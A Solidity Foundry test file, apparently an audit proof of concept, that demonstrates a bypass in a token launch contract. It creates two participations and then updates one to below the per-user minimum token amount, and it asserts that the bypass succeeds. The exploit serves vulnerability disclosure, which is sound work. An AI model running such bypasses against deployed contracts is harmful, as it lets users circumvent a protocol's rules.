// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_128_L01_r1 is ExhibitHarness {
    bytes32 internal constant PART_ID_1 = keccak256("exploit.part1");
    bytes32 internal constant PART_ID_2 = keccak256("exploit.part2");
    bytes32 internal constant PART_ID_3 = keccak256("exploit.part3");
    bytes32 internal constant USER_ID = keccak256("exploit.user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);

        _setupLaunchGroup();
        _createTwoParticipations();
        _performBelowMinUpdate();
    }

    function _createTwoParticipations() private {
        uint256 amount = 1000 * 10 ** launch.tokenDecimals();

        vm.startPrank(user1);
        currency.approve(address(launch), amount * 2);
        vm.stopPrank();

        _createParticipation(PART_ID_1, amount);
        _createParticipation(PART_ID_2, amount);
    }

    function _createParticipation(bytes32 participationId, uint256 tokenAmount) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.prank(user1);
        launch.participate(request, signature);
    }

    function _performBelowMinUpdate() private {
        uint256 belowMin = 499 * 10 ** launch.tokenDecimals();

        UpdateParticipationRequest memory request = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_3,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: belowMin,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.prank(user1);
        bool ok = _bypass(
            "updateParticipation below minTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (request, signature))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_3);
        assertEq(info.tokenAmount, belowMin, "new participation should be below min");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID),
            1499 * 10 ** launch.tokenDecimals(),
            "aggregate user total should remain above min"
        );
    }
}
